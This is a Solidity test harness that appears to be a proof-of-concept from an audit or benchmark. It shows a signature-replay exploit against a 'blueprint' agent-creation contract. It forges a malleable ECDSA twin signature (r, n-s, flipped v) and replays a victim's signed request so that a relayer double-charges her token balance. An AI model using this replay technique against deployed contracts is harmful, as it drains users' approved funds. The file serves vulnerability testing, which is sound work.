// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9017_L07_r1 is ExhibitHarness {
    uint256 constant N = 0xFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFFEBAAEDCE6AF48A03BBFD25E8CD0364141;

    function _setup() private returns (address alice, uint256 pk) {
        pk = 0xA11CE;
        alice = vm.addr(pk);
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 1); // dust cost regime
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _sig(uint256 pk, bytes32 pid, string memory prop, string memory url)
        private
        view
        returns (bytes memory sig, bytes memory twin)
    {
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        sig = abi.encodePacked(r, s, v);
        // malleable twin: (r, n - s, flipped v)
        bytes32 s2 = bytes32(N - uint256(s));
        uint8 v2 = v == 27 ? 28 : 27;
        twin = abi.encodePacked(r, s2, v2);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        (address alice, uint256 pk) = _setup();
        address relayer = makeAddr("relayer");
        _victim(alice);
        _attacker(relayer);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        bytes32 pid = bytes32(0x2723a34e38d0f0aa09ce626f00aa23c0464b52c75516cf3203cc4c9afeaf2980);
        string memory prop = "proposal";
        string memory url = "https://app.crestal.network";
        (bytes memory sig, bytes memory twin) = _sig(pk, pid, prop, url);

        // relayer submits the original signed request (legitimate relaying)
        vm.prank(relayer);
        blueprint.createAgentWithTokenWithSig(pid, prop, dummyAddress, url, address(mockToken), sig);

        uint256 before = mockToken.balanceOf(alice);

        // replay 1: malleable twin signature, same params
        vm.prank(relayer);
        (bool ok1,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithTokenWithSig.selector,
                pid, prop, dummyAddress, url, address(mockToken), twin
            )
        );
        // replay 2: identical signature bytes again
        vm.prank(relayer);
        (bool ok2,) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createAgentWithTokenWithSig.selector,
                pid, prop, dummyAddress, url, address(mockToken), sig
            )
        );

        uint256 drained = before - mockToken.balanceOf(alice);
        assertTrue(ok1 || ok2, "replays both reverted");
        assertGt(drained, 1, "alice not double-charged");
    }
}
